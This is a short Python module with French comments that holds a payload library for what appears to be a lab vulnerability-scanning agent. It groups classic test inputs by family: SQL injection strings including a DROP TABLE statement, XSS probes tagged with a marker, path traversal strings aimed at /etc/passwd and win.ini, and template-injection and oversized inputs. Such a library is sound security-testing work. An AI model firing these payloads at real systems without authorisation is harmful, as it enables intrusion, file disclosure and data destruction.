"""
Bibliothèque de "payloads" : les entrées bizarres qu'on envoie à la cible.

Un payload = une chaîne de caractères conçue pour provoquer un comportement
anormal si une faille existe. On les range par FAMILLE, car chaque famille
cherche un type de faille différent et se détecte différemment.

C'est volontairement une liste courte et lisible. Plus tard, l'agent pourra
la générer dynamiquement (mutation, grammaire, LLM), mais on commence simple.
"""

# Chaque payload porte un petit "marqueur" unique quand c'est utile, pour
# qu'on puisse le retrouver sans ambiguïté dans la réponse HTML (utile pour XSS).

PAYLOADS = {
    # --- Injection SQL ----------------------------------------------------
    # L'idée : casser la syntaxe de la requête. Si l'appli concatène notre
    # entrée dans du SQL, une simple apostrophe fait planter la requête.
    "sqli": [
        "'",
        "\"",
        "')",
        "' OR '1'='1",
        "' OR 1=1 -- ",
        "' UNION SELECT NULL -- ",
        "admin'-- ",
        "'; DROP TABLE x; -- ",   # on ne détruit rien : la cible n'a pas de table 'x'
    ],

    # --- Cross-Site Scripting (XSS) --------------------------------------
    # L'idée : voir si notre HTML/JS est renvoyé TEL QUEL dans la page.
    # Le marqueur "zdlab" permet de retrouver le payload sans faux positif.
    "xss": [
        "<script>alert('zdlab')</script>",
        "<img src=x onerror=\"/*zdlab*/\">",
        "\"><svg onload=/*zdlab*/>",
        "'><b>zdlab</b>",
    ],

    # --- Traversée de répertoire (Path Traversal) ------------------------
    # L'idée : sortir du dossier prévu pour lire des fichiers système.
    "path": [
        "../../../../etc/passwd",
        "..\\..\\..\\windows\\win.ini",
        "....//....//etc/passwd",
    ],

    # --- Caractères de contrôle / entrées "sales" ------------------------
    # Pour voir si l'appli gère mal les cas limites (null byte, format, etc.).
    "weird": [
        "%00",
        "{{7*7}}",      # template injection : si "49" apparaît, c'est suspect
        "${7*7}",
        "A" * 5000,     # entrée très longue -> débordement / timeout ?
    ],
}

# Une entrée "neutre" de référence : elle NE doit PAS déclencher d'anomalie.
# On l'envoie d'abord pour mesurer le comportement normal de la cible.
BENIGN = "alice"


def all_payloads():
    """Génère (famille, payload) pour toutes les familles. Pratique à itérer."""
    for family, items in PAYLOADS.items():
        for p in items:
            yield family, p
